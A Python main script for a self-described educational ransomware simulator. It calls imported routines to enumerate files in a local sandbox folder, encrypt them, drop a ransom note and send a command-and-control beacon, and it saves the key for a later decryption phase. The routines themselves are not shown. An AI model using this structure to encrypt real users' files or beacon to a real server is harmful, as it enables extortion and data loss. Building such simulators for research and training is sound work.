import os
import sys
sys.path.insert(0, os.path.dirname(__file__))

from simulator.enumerator  import enumerate_files
from simulator.encryptor   import generate_key, encrypt_files
from simulator.note_dropper import drop_note
from simulator.c2_beacon   import send_beacon

SANDBOX_PATH = os.path.join(os.path.dirname(__file__), 'sandbox')
KEY_PATH     = os.path.join(os.path.dirname(__file__), 'keys', 'master.key')

def main():
    print("=" * 50)
    print("  RANSOMWARE BEHAVIOR SIMULATOR — Phase 1")
    print("  [FOR EDUCATIONAL/RESEARCH USE ONLY]")
    print("=" * 50)

    # Safety check — never run outside sandbox
    if not os.path.exists(SANDBOX_PATH):
        print("[ERROR] Sandbox folder not found. Aborting.")
        return

    key     = generate_key(KEY_PATH)
    targets = enumerate_files(SANDBOX_PATH)
    encrypt_files(targets, key)
    drop_note(SANDBOX_PATH, key_id=key[:8].hex())
    send_beacon(victim_id="DEMO-001", key_id=key[:8].hex())

    print("\n[DONE] Simulation complete. Check sandbox/ folder.")
    print("[TIP]  The key is saved in keys/master.key — use it in Phase 2 to decrypt.")

if __name__ == '__main__':
    main()